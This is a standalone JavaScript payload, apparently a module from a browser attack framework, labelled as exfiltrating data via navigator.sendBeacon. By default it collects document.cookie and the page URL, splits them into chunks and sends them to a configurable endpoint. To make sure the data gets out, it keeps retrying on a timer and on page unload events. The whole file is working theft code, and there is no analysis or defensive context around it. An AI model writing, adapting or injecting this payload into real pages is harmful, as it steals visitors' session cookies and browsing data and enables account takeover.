// Exfiltrate data via navigator.sendBeacon with chunking
(async function(args, report) {
  var data = (args && args.data) || (document.cookie || 'no-cookies');
  var url = (args && args.url) || (window.location.origin + '/collect/beacon');
  var contentType = (args && args.content_type) || 'application/x-www-form-urlencoded';

  if (typeof navigator.sendBeacon !== 'function') {
    return { success: false, error: 'sendBeacon not supported' };
  }

  var pendingQueue = [];
  var maxChunkSize = (args && args.chunk_size) || 65000;

  function buildPayload(content) {
    if (contentType === 'application/x-www-form-urlencoded') {
      var params = new URLSearchParams();
      params.append('d', content);
      params.append('t', Date.now().toString());
      params.append('u', window.location.href);
      return params;
    } else if (contentType === 'application/json') {
      return new Blob([JSON.stringify({
        d: content,
        t: Date.now(),
        u: window.location.href
      })], { type: 'application/json' });
    } else {
      return new Blob([content], { type: contentType });
    }
  }

  function sendChunk(chunk) {
    var payload = buildPayload(chunk);
    return navigator.sendBeacon(url, payload);
  }

  var chunks = [];
  if (data.length <= maxChunkSize) {
    chunks.push(data);
  } else {
    for (var i = 0; i < data.length; i += maxChunkSize) {
      chunks.push(data.substring(i, i + maxChunkSize));
    }
  }

  var sent = 0;
  var failed = 0;

  for (var j = 0; j < chunks.length; j++) {
    var ok = sendChunk(chunks[j]);
    if (ok) {
      sent++;
    } else {
      failed++;
      pendingQueue.push(chunks[j]);
    }
  }

  var unloadHandler = function() {
    for (var k = 0; k < pendingQueue.length; k++) {
      try {
        sendChunk(pendingQueue[k]);
      } catch(e) {}
    }
    pendingQueue = [];
  };

  if (pendingQueue.length > 0) {
    report.listen(window, 'beforeunload', unloadHandler);
    report.listen(window, 'unload', unloadHandler);
    report.listen(window, 'pagehide', unloadHandler);

    var retryCount = 0;
    var maxRetries = 30;
    var retryInterval = report.setInterval(function() {
      if (pendingQueue.length === 0 || retryCount >= maxRetries) {
        report.stop();
        return;
      }
      retryCount++;
      var retry = pendingQueue.shift();
      var ok = sendChunk(retry);
      if (!ok) {
        pendingQueue.unshift(retry);
      } else {
        sent++;
        failed--;
      }
    }, 1000);

    report.setTimeout(function() {
      report.stop();
    }, 30000);

    return {
      persistent: true,
      stop: function() {
        return {
          success: sent > 0,
          sent: sent,
          failed: failed,
          pending: pendingQueue.length,
          total_chunks: chunks.length,
          data_length: data.length,
          url: url,
          timestamp: Date.now()
        };
      }
    };
  }

  return {
    success: sent > 0,
    sent: sent,
    failed: failed,
    pending: pendingQueue.length,
    total_chunks: chunks.length,
    data_length: data.length,
    url: url,
    timestamp: Date.now()
  };
})
